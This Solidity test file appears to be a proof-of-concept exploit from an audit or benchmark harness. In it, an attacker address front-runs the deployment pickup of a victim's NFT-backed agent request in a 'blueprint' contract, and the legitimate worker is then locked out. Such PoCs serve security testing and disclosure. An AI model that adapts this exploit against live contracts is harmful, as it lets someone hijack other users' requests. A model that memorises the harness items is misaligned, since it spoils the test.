// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_446_L04_r1 is ExhibitHarness {
    MockERC721 internal nft;
    address internal victim = address(0xB0B);
    address internal attacker = address(0xA77A);
    address internal worker = address(0xC0FFEE);

    function _createNftRequest(uint256 tokenId, bytes32 pid) internal returns (bytes32 req) {
        nft.mint(victim, tokenId);
        vm.prank(victim);
        req = blueprint.createAgentWithNFT(
            pid,
            "base64Proposal",
            address(0),
            "serverURL",
            tokenId
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        bytes32 pid1 = keccak256("project1");
        bytes32 pid2 = keccak256("project2");
        bytes32 req1 = _createNftRequest(1, pid1);
        bytes32 req2 = _createNftRequest(2, pid2);

        vm.prank(worker);
        bool okBefore = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1)
        );
        assertTrue(okBefore, "before probe failed");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid2, req2);
        (, address deployWorker) = blueprint.requestDeploymentStatus(req2);
        assertEq(deployWorker, attacker, "attacker did not pick up");

        vm.prank(worker);
        bool okAfter = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        assertFalse(okAfter, "after probe should revert");
    }
}
